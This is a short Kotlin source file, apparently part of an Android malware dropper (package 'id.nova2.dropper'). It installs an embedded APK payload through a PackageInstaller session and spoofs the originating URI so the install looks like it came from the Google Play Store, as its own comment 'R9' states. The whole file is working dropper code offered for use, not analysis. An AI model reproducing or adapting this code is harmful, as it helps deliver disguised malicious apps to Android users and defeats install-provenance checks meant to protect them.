package id.nova2.dropper

import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.content.pm.PackageInstaller
import android.net.Uri

/** R9: PackageInstaller session with a Play-Store-looking originating URI. */
object InstallHelper {

    const val ACTION_RESULT = "id.nova2.dropper.INSTALL_RESULT"

    fun install(ctx: Context, apk: ByteArray) {
        val pi = ctx.packageManager.packageInstaller
        val params = PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL)
        params.setOriginatingUri(Uri.parse("https://play.google.com/store/apps/details?id=id.nova2.agent"))
        val id = pi.createSession(params)
        pi.openSession(id).use { s ->
            s.openWrite("base.apk", 0, apk.size.toLong()).use { out ->
                out.write(apk)
                s.fsync(out)
            }
            val i = Intent(ctx, InstallResultReceiver::class.java).setAction(ACTION_RESULT)
            val pending = PendingIntent.getBroadcast(
                ctx, 0, i, PendingIntent.FLAG_MUTABLE or PendingIntent.FLAG_UPDATE_CURRENT,
            )
            s.commit(pending.intentSender)
        }
    }
}
